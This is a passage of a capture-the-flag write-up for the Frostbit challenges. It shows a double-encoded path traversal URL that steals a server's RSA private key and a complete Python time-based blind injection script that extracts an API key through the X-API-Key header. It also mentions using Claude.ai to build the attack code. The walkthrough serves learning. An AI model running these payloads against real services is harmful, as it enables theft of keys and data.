![image](https://github.com/user-attachments/assets/f1735bf2-130e-4e80-92fc-35d10f0b5c6a)

`{"debug":true,"error":"Status Id File Not Found"}`

##### Getting digest to 0's

![Arth](https://github.com/user-attachments/assets/afa55cfd-2119-4237-8694-96d3fefbf7e1)

We have a working path, but we are being defeated by the digest.

`%252E%252E%252F%252E%252E%252F%252E%252E%252F%252E%252E%252Fetc%252Fnginx%252Fcerts%252Fapi.frostbit.app.key`

Now we need to put the nonce to use, the nonce is not just text `ba3681cd3bc784ed` that is totally hex. Remember `self.nonce_bytes[count_nonce_mod]`, that is actually the bytes of the `nonce` if we can introduce that into the path we should be able to create the cascading 0's we need. I got Cluade.ai to make me a version of the hash function that I could feed my own path into and have it generate the digest. The key is repeat the nonce twice to match the size of the digest. This was a struggle, I think I worked on this for 4 days with help from the channel, but eventually I got it to work.

The nonce needs to be in the path as hex, and the / are double escaped. 

`x%25ba%2536%2581%25cd%253b%25c7%2584%25ed%25ba%2536%2581%25cd%253b%25c7%2584%25ed` is `x%ba%36%81%cd%3b%c7%84%ed%ba%36%81%cd%3b%c7%84%ed` or `ba3681cd3bc784edba3681cd3bc784ed`.

Here is my working fetch for the RSA private key.

`https://api.frostbit.app/view/..%252F..%252F..%252F..%252Fx%25ba%2536%2581%25cd%253b%25c7%2584%25ed%25ba%2536%2581%25cd%253b%25c7%2584%25ed%252F..%252Fetc%252Fnginx%252Fcerts%252Fapi.frostbit.app.key/3462c5eb-4315-4b47-91e2-ed358b5cfd0d/status?digest=00000000000000000000000000000000&debug=true`

![image](https://github.com/user-attachments/assets/40554015-00d0-4a6e-a154-4a55fedbef16)

The good news is we still have work work to do, I mean we don't have work to do. I got Cluade.ai to do it for me, what a beauty.

![image](https://github.com/user-attachments/assets/b0e73d16-ce24-4c4f-8b9f-8c184680c0e7)

```
from cryptography.hazmat.primitives import serialization, padding
from cryptography.hazmat.primitives.asymmetric import padding as asymmetric_padding
from cryptography.hazmat.backends import default_backend
import base64

def decrypt_with_rsa(encrypted_key_hex, private_key_pem):
    # Load the private key
    private_key = serialization.load_pem_private_key(
        private_key_pem.encode(),
        password=None,
        backend=default_backend()
    )
    
    # Convert hex string to bytes
    encrypted_data = bytes.fromhex(encrypted_key_hex)
    
    # Decrypt the data
    decrypted_data = private_key.decrypt(
        encrypted_data,
        asymmetric_padding.PKCS1v15()
    )
    
    return decrypted_data

# Your encrypted key and private key
encrypted_key = "1f4....a07"

private_key = """-----BEGIN RSA PRIVATE KEY-----
MII...hI=
-----END RSA PRIVATE KEY-----"""

try:
    # Attempt to decrypt
    decrypted_data = decrypt_with_rsa(encrypted_key, private_key)
    
    # Try to decode as various formats
    print("Decrypted data as hex:", decrypted_data.hex())
    try:
        print("Decrypted data as UTF-8:", decrypted_data.decode('utf-8'))
    except UnicodeDecodeError:
        print("Data is not valid UTF-8")
    try:
        print("Decrypted data as base64:", base64.b64encode(decrypted_data).decode())
    except:
        print("Could not encode as base64")
        
except Exception as e:
    print(f"Decryption failed: {str(e)}")
```

And the output from Jim.

```
python jim.py 
Decrypted data as hex: 37393934356633393061613834616466613565303865303862386433646134372c62613336383163643362633738346564
Decrypted data as UTF-8: 79945f390aa84adfa5e08e08b8d3da47,ba3681cd3bc784ed
Decrypted data as base64: Nzk5NDVmMzkwYWE4NGFkZmE1ZTA4ZTA4YjhkM2RhNDcsYmEzNjgxY2QzYmM3ODRlZA==
```

We got the key out and the nonce back out. `Decrypted data as UTF-8: 79945f390aa84adfa5e08e08b8d3da47,ba3681cd3bc784ed`

I was going to write something to do this, but cyberchef will do.

![image](https://github.com/user-attachments/assets/8b9022bd-c393-4a0e-a481-d293a076f803)

Add the file as input in cyberchef.

![image](https://github.com/user-attachments/assets/fde49285-9173-4c0e-91c9-6100accd39c1)

![image](https://github.com/user-attachments/assets/fb64c8c6-f297-4c8a-bb6b-0be8e502f82f)

![image](https://github.com/user-attachments/assets/f5439e86-6508-4b11-8ac5-bebf1f9e79cc)

AES Decrypt, mode CBC, input RAW, output RAW. Don't be like me and forget that the script gives you the values in UTF8....

We just need to enter the name at line 440.

`440,Xena Xtreme,13,Naughty,Had a surprise science experiment in the garage and left a mess with the supplies`

![image](https://github.com/user-attachments/assets/336fcbcf-d0a7-4487-9c34-ad9fd76ebf82)

What a tough challenge.

![barf-gnome](https://github.com/user-attachments/assets/d2d7200f-1d08-4c24-9d33-7c673060477c)


### Deactivate Frostbit Naughty-Nice List Publication

This one was fun once I got it started. It could have been my limited abilities on the last one but the hints made sense to me on this.

![caveman](https://github.com/user-attachments/assets/da7d9215-098c-4c6c-afd3-ada59b6b8c39)

The first hint from Dusty.

![image](https://github.com/user-attachments/assets/f0eb6dff-d9c0-4c35-ae4a-d9b64e2bcf58)

The big word here is the bolded `blind`, and `slumber` in the title. I can't say I actually read the rest of it.

We also get a big hint previously. 

`Error msg: Unauthorized access attempt. /api/v1/frostbitadmin/bot/<botuuid>/deactivate, authHeader: X-API-Key, status: Invalid Key, alert: Warning, recipient: Wombley`

I mean deactivate is right in the name, and it has a field in the header literally spelled out for us.

Lets give it a poke, do not forget `debug=true` it's the same site as before.

```
curl -X GET https://api.frostbit.app/api/v1/frostbitadmin/bot/3462c5eb-4315-4b47-91e2-ed358b5cfd0d/deactivate?debug=true -H "X-API-Key: ' "

{"debug":true,"error":"Timeout or error in query:\nFOR doc IN config\n    FILTER doc.<key_name_omitted> == '{user_supplied_x_api_key}'\n    <other_query_lines_omitted>\n    RETURN doc"}

```

Ok so what DBMS is it?

![Sherlock](https://github.com/user-attachments/assets/663d55c2-698f-4a67-8490-fd290c8d7592)

I know who to ask.

![image](https://github.com/user-attachments/assets/4dddbd6b-0cf8-4bb5-81ac-a11137f0125f)

So we know we have a blind SQL, it seems to be with X-API-Key, so then how are we supposed to get any information out of the db?

Slumber that is how, as in sleep. We query one character at a time and if it is equal then we sleep, we will have to brute force every position / character but it will work.

If Claude.ai is in a good mood it will even help you create the injection, then you can ask it to even make a loop for you. It took a couple interactions with it be we got a good working script.

`"X-API-Key": "a' OR SUBSTRING(ATTRIBUTES(doc)[{field_index}], {position}, 1) == '{character}' ? sleep(2) : null OR 'a' == 'a"`

```
import requests
import time
import string

API_URL = "https://api.frostbit.app/api/v1/frostbitadmin/bot/3462c5eb-4315-4b47-91e2-ed358b5cfd0d/deactivate?debug=true"
HEADERS = {"X-API-Key": "a' OR SUBSTRING(ATTRIBUTES(doc)[{field_index}], {position}, 1) == '{character}' ? sleep(2) : null OR 'a' == 'a"}

CHARACTER_SET = string.ascii_letters + string.digits + "-" + " " + "_={}[]().,@!#$%^&*:/"

# Function to send request and measure response time
def send_request(position, char):
    header = HEADERS["X-API-Key"].format(field_index=0, position=position, character=char)
    start_time = time.time()
    try:
        response = requests.get(API_URL, headers={"X-API-Key": header}, timeout=5)
    except requests.exceptions.Timeout:
        # If the request times out (likely due to SLEEP)
        return 5000
    except requests.exceptions.RequestException as e:
        print(f"Request failed: {e}")
        return -1
    end_time = time.time()
    return (end_time - start_time) * 1000  # Convert to ms

# Function to test a specific character at a given position
def test_character(position, char):
    # First test
    response_time = send_request(position, char)
    if not (2101 <= response_time <= 2600):
        return False
    time.sleep(1)  # Sleep before retesting

    # Second test
    response_time = send_request(position, char)
    if 2101 <= response_time <= 2600:
        return True
    return False

# Main loop to test positions and characters
def main():
    result = []
    for position in range(0, 10):  # Positions 1 to 15
        confirmed_chars = []
        for char in CHARACTER_SET:  # Characters a-z, A-Z, 0-9, and -
            print(f"Testing position {position}, character '{char}'...")
            response_time = send_request(position, char)

            if response_time < 350:
                print(f"Position {position}, character '{char}': True Negative ({response_time:.2f}ms)")
                continue
            elif 351 <= response_time <= 2100:
                print(f"Position {position}, character '{char}': Retest ({response_time:.2f}ms)")
                continue
            elif 2101 <= response_time <= 2600:
                print(f"Position {position}, character '{char}': Possible Positive ({response_time:.2f}ms)")
                if test_character(position, char):
                    print(f"Position {position}, character '{char}' confirmed Positive.")
                    confirmed_chars.append(char)
            else:
                print(f"Position {position}, character '{char}': Retest ({response_time:.2f}ms)")

        # If multiple confirmed positives, retest until only one remains
        while len(confirmed_chars) > 1:
            print(f"Multiple confirmed characters at position {position}: {confirmed_chars}. Retesting...")
            for char in confirmed_chars[:]:
                if not test_character(position, char):
                    print(f"Character '{char}' failed retest and is removed.")
                    confirmed_chars.remove(char)

        if confirmed_chars:
            result.append(confirmed_chars[0])
        else:
            result.append('?')
    print("Final result string:", ''.join(result))

if __name__ == "__main__":
    main()
```

My first iteration I was only testing for `a-z` and it did work when it matched. What was needed was `A-Z`, by the final revision I had added `0-9` and `_={}[]().,@!#$%^&*:/`

Running this script will have the following output.

`Final result string: deactivate_api_key`

That was not the answer we wanted, I tried it and it did not work. What if we were targeting the wrong thing?

Change 

`HEADERS = {"X-API-Key": "a' OR SUBSTRING(ATTRIBUTES(doc)[{field_index}], {position}, 1) == '{character}' ? sleep(2) : null OR 'a' == 'a"}`

To

`HEADERS = {"X-API-Key": "a' OR SUBSTRING(doc.deactivate_api_key, {position}, 1) == '{character}' ? sleep(2) : null OR 'a' == 'a"}`

We are filling in this.

```
{"debug":true,"error":"Timeout or error in query:\nFOR doc IN config\n    FILTER doc.<key_name_omitted> == '{user_supplied_x_api_key}'\n    <other_query_lines_omitted>\n    RETURN doc"}
```

The first is getting the `key_name_omitted` value, the second is getting what is in `doc.key_name_omitted`. Then we need to rerun it.

`Final result string: abe7a6ad-715e-4`

I think we might need more characters...

`Final result string: abe7a6ad-715e-4e6a-901b-c9279a964f91`

Now we have it, I kicked the characters up to 45 which was too many but I was enjoying a canoeing video. Now we can do the last step. We just need to supply our key with X-API-Key.

```
curl -X GET https://api.frostbit.app/api/v1/frostbitadmin/bot/3462c5eb-4315-4b47-91e2-ed358b5cfd0d/deactivate?debug=true -H "X-API-Key: abe7a6ad-715e-4e6a-901b-c9279a964f91"
{"message":"Response status code: 200, Response body: {\"result\":\"success\",\"rid\":\"3462c5eb-4315-4b47-91e2-ed358b5cfd0d\",\"hash\":\"56ad9c2d8e36be0f5fafa4ee4438a83545af1c9b2d472f35f480bf2dd1486c3a\",\"uid\":\"64084\"}\nPOSTED WIN RESULTS FOR RID 3462c5eb-4315-4b47-91e2-ed358b5cfd0d","status":"Deactivated"}
```

Whew all done, well we are still many weeks away from fishing on the water here. I'll need to find something else to do.

![image](https://github.com/user-attachments/assets/2b7d022d-632d-4c04-927d-75269fd83b0d)


